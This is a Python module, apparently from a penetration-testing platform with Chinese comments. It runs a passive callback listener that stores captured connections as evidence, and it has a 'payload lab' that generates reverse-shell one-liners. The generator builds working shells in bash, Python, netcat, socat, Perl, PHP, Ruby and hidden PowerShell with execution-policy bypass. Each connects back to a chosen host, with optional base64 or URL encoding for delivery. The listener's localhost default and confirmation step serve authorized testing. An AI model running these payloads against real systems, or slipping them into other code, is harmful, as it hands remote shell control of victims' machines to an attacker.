"""回连监听与 Payload Lab（渗透并行能力）：三形态出口解析 + 被动接收留痕 + 载荷模板。

安全边界：
- 监听默认只绑 127.0.0.1；开启监听必须显式 confirm=True（对应 ask 层人工确认语义）；
- 仅做**被动接收与留痕**（不向被控端发送命令），捕获内容写入 ``c2_sessions`` 表供证据引用；
- 三形态回连地址解析：direct（平台直连）/ ssh（复用 OOB 的 SSH 反向隧道中继）/ manual（已有手工转发）。
"""
from __future__ import annotations

import base64
import hashlib
import socket
import sqlite3
import threading
import uuid
from datetime import datetime, timezone
from typing import Any
from urllib.parse import quote

_LOCK = threading.Lock()
_LISTENERS: dict[str, dict[str, Any]] = {}
_MAX_CAPTURE_BYTES = 8192


def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def _db_path(db_path: str | None = None) -> str:
    if db_path:
        return str(db_path)
    try:
        from app.db import session as _session

        return str(getattr(_session, "DB_PATH", "") or "")
    except Exception:
        return ""


def _conn(db_path: str | None = None):
    path = _db_path(db_path)
    if not path:
        return None
    try:
        conn = sqlite3.connect(path, timeout=5.0)
        conn.row_factory = sqlite3.Row
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS c2_sessions (
                id TEXT PRIMARY KEY,
                listener_id TEXT NOT NULL DEFAULT '',
                task_id TEXT NOT NULL DEFAULT '',
                bind_addr TEXT NOT NULL DEFAULT '',
                remote_addr TEXT NOT NULL DEFAULT '',
                remote_ip TEXT NOT NULL DEFAULT '',
                remote_port INTEGER NOT NULL DEFAULT 0,
                bytes_received INTEGER NOT NULL DEFAULT 0,
                preview TEXT NOT NULL DEFAULT '',
                proof_sha256 TEXT NOT NULL DEFAULT '',
                created_at TEXT NOT NULL DEFAULT '',
                updated_at TEXT NOT NULL DEFAULT ''
            )
            """
        )
        return conn
    except Exception:
        return None


def _record_session(
    *, listener_id: str, task_id: str, bind_addr: str, remote_addr: str, blob: bytes, db_path: str | None = None
) -> str | None:
    conn = _conn(db_path)
    if conn is None:
        return None
    sid = uuid.uuid4().hex[:16]
    now = _now_iso()
    remote_ip, _, remote_port = remote_addr.partition(":")
    try:
        conn.execute(
            "INSERT INTO c2_sessions (id, listener_id, task_id, bind_addr, remote_addr, remote_ip, remote_port,"
            " bytes_received, preview, proof_sha256, created_at, updated_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
            (
                sid, listener_id, task_id, bind_addr, remote_addr,
                remote_ip, int(remote_port or 0) if remote_port.isdigit() else 0,
                len(blob), blob[:400].decode("utf-8", errors="replace"),
                hashlib.sha256(blob).hexdigest(), now, now,
            ),
        )
        conn.commit()
        return sid
    except Exception:
        return None
    finally:
        conn.close()


def list_sessions(*, listener_id: str = "", task_id: str = "", limit: int = 30, db_path: str | None = None) -> list[dict[str, Any]]:
    conn = _conn(db_path)
    if conn is None:
        return []
    try:
        clauses: list[str] = []
        params: list[Any] = []
        if listener_id:
            clauses.append("listener_id = ?")
            params.append(listener_id)
        if task_id:
            clauses.append("task_id = ?")
            params.append(task_id)
        where = (" WHERE " + " AND ".join(clauses)) if clauses else ""
        rows = conn.execute(
            f"SELECT * FROM c2_sessions{where} ORDER BY created_at DESC LIMIT ?",
            [*params, max(1, min(int(limit or 30), 200))],
        ).fetchall()
        return [dict(r) for r in rows]
    except Exception:
        return []
    finally:
        conn.close()


def _resolve_endpoint(mode: str, bind_host: str, port: int, manual_endpoint: str, advertise_host: str) -> tuple[str, str]:
    """返回 (callback_endpoint, error)。"""
    if mode == "direct":
        host = advertise_host or (bind_host if bind_host not in ("0.0.0.0", "::") else "127.0.0.1")
        return f"{host}:{port}", ""
    if mode == "ssh":
        try:
            from app.tools.oob_verifier import get_oob_relay_settings

            cfg = get_oob_relay_settings()
            ssh_host = str(cfg.get("ssh_host") or "").strip()
            if not ssh_host:
                return "", "SSH 中继未配置：请先在回连设置中填写 ssh_host / remote_bind_port"
            remote_port = int(cfg.get("remote_bind_port") or port)
            return f"{ssh_host}:{remote_port}", ""
        except Exception as exc:  # noqa: BLE001
            return "", f"读取 SSH 中继配置失败: {exc}"
    if mode == "manual":
        ep = str(manual_endpoint or "").strip()
        if not ep:
            return "", "manual 模式必须提供 manual_endpoint（如 203.0.113.5:4444）"
        return ep, ""
    return "", f"不支持的 mode: {mode}（可选 direct / ssh / manual）"


def _serve(listener_id: str, rec: dict[str, Any]) -> None:
    sock: socket.socket = rec["sock"]
    while rec.get("active"):
        try:
            client, addr = sock.accept()
        except OSError:
            break
        try:
            client.settimeout(1.2)
            chunks: list[bytes] = []
            total = 0
            while total < _MAX_CAPTURE_BYTES:
                try:
                    data = client.recv(min(4096, _MAX_CAPTURE_BYTES - total))
                except socket.timeout:
                    break
                if not data:
                    break
                chunks.append(data)
                total += len(data)
            blob = b"".join(chunks)
            remote_addr = f"{addr[0]}:{addr[1]}" if isinstance(addr, tuple) else str(addr)
            if blob:
                sid = _record_session(
                    listener_id=listener_id,
                    task_id=rec.get("task_id", ""),
                    bind_addr=rec.get("bind", ""),
                    remote_addr=remote_addr,
                    blob=blob,
                    db_path=rec.get("db_path"),
                )
                with _LOCK:
                    rec["sessions"] = int(rec.get("sessions", 0)) + 1
                    if sid:
                        rec["last_session_id"] = sid
        except Exception:  # noqa: BLE001
            pass
        finally:
            try:
                client.close()
            except Exception:
                pass


def start_listener(
    *,
    task_id: str = "",
    mode: str = "direct",
    port: int = 0,
    bind_host: str = "127.0.0.1",
    manual_endpoint: str = "",
    advertise_host: str = "",
    confirm: bool = False,
    db_path: str | None = None,
) -> dict[str, Any]:
    """启动被动回连监听（需 confirm=True 人工确认）；返回解析后的回调地址。"""
    mode = str(mode or "direct").strip().lower()
    if mode not in ("direct", "ssh", "manual"):
        return {"ok": False, "error": f"不支持的 mode: {mode}（可选 direct / ssh / manual）"}
    if not confirm:
        return {
            "ok": False,
            "approval_required": True,
            "error": "开启回连监听属于平台能力边界变更，必须显式 confirm=true 确认后执行",
        }
    bind = str(bind_host or "127.0.0.1").strip() or "127.0.0.1"
    try:
        want_port = int(port or 0)
    except (TypeError, ValueError):
        return {"ok": False, "error": "port 必须为整数"}
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((bind, want_port))
        sock.listen(8)
        bound_port = int(sock.getsockname()[1])
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "error": f"监听端口绑定失败: {exc}"}

    endpoint, err = _resolve_endpoint(mode, bind, bound_port, manual_endpoint, advertise_host)
    if err:
        try:
            sock.close()
        except Exception:
            pass
        return {"ok": False, "error": err}

    listener_id = uuid.uuid4().hex[:12]
    rec: dict[str, Any] = {
        "id": listener_id,
        "sock": sock,
        "task_id": str(task_id or ""),
        "mode": mode,
        "bind_host": bind,
        "port": bound_port,
        "bind": f"{bind}:{bound_port}",
        "callback_endpoint": endpoint,
        "created_at": _now_iso(),
        "sessions": 0,
        "active": True,
        "db_path": db_path,
    }
    thread = threading.Thread(target=_serve, args=(listener_id, rec), daemon=True, name=f"riddle-c2-{listener_id}")
    rec["thread"] = thread
    with _LOCK:
        _LISTENERS[listener_id] = rec
    thread.start()
    return {
        "ok": True,
        "listener_id": listener_id,
        "mode": mode,
        "bind": rec["bind"],
        "callback_endpoint": endpoint,
        "guidance": (
            f"在目标上执行指向 {endpoint} 的回连命令（可用 payload_lab 生成载荷），"
            f"收到连接后调用 GET /api/p4/c2/sessions?listener_id={listener_id} 读取捕获证据。"
        ),
    }


def stop_listener(listener_id: str) -> dict[str, Any]:
    with _LOCK:
        rec = _LISTENERS.get(listener_id)
    if rec is None:
        return {"ok": False, "error": "监听不存在或已停止"}
    rec["active"] = False
    try:
        rec["sock"].close()
    except Exception:
        pass
    return {"ok": True, "listener_id": listener_id, "sessions": int(rec.get("sessions", 0))}


def listener_status() -> list[dict[str, Any]]:
    with _LOCK:
        rows = list(_LISTENERS.values())
    return [
        {
            "listener_id": r["id"], "task_id": r.get("task_id", ""), "mode": r.get("mode", ""),
            "bind": r.get("bind", ""), "callback_endpoint": r.get("callback_endpoint", ""),
            "active": bool(r.get("active")), "sessions": int(r.get("sessions", 0)),
            "last_session_id": r.get("last_session_id", ""), "created_at": r.get("created_at", ""),
        }
        for r in rows
    ]


def _payload_templates(host: str, port: int) -> dict[str, str]:
    return {
        "bash": f"bash -i >& /dev/tcp/{host}/{port} 0>&1",
        "bash_196": f"0<&196;exec 196<>/dev/tcp/{host}/{port}; sh <&196 >&196 2>&196",
        "python3": (
            "python3 -c 'import socket,subprocess,os;s=socket.socket();"
            f's.connect(("{host}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);'
            'os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\''
        ),
        "nc": f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {host} {port} >/tmp/f",
        "socat": f"socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{host}:{port}",
        "perl": (
            "perl -e 'use Socket;$i=\"" + host + "\";$p=" + str(port) + ";"
            "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");"
            "open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"
        ),
        "php": (
            "php -r '$sock=fsockopen(\"" + host + "\"," + str(port) + ");"
            "exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ),
        "ruby": f"ruby -rsocket -e'f=TCPSocket.open(\"{host}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
        "powershell": (
            "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \""
            f"$c=New-Object System.Net.Sockets.TCPClient('{host}',{port});$s=$c.GetStream();"
            "[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
            "$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);"
            "$sb=(iex $d 2>&1|Out-String);$sB=[text.encoding]::ASCII.GetBytes($sb);"
            "$s.Write($sB,0,$sB.Length);$s.Flush()};$c.Close()\""
        ),
    }


def generate_payload(kind: str, host: str, port: int, encode: str = "raw") -> dict[str, Any]:
    """生成回连载荷（仅用于授权目标验证）；encode: raw / base64 / url。"""
    k = str(kind or "bash").strip().lower()
    host = str(host or "").strip()
    try:
        p = int(port or 0)
    except (TypeError, ValueError):
        return {"ok": False, "error": "port 必须为整数"}
    if not host or not (1 <= p <= 65535):
        return {"ok": False, "error": "host 必填且 port 必须在 1-65535"}
    templates = _payload_templates(host, p)
    if k not in templates:
        return {"ok": False, "error": f"不支持的 kind: {kind}（可选：{sorted(templates.keys())}）"}
    raw = templates[k]
    enc = str(encode or "raw").strip().lower()
    if enc == "raw":
        payload = raw
    elif enc == "base64":
        if k == "powershell":
            b64 = base64.b64encode(raw.encode("utf-16le")).decode("ascii")
            payload = f"powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {b64}"[:8]
            payload = f"powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {b64}"
        else:
            b64 = base64.b64encode(raw.encode("utf-8")).decode("ascii")
            payload = f"echo {b64} | base64 -d | bash"
    elif enc == "url":
        payload = quote(raw, safe="")
    else:
        return {"ok": False, "error": f"不支持的 encode: {encode}（可选 raw / base64 / url）"}
    return {"ok": True, "kind": k, "host": host, "port": p, "encode": enc, "payload": payload, "raw": raw}
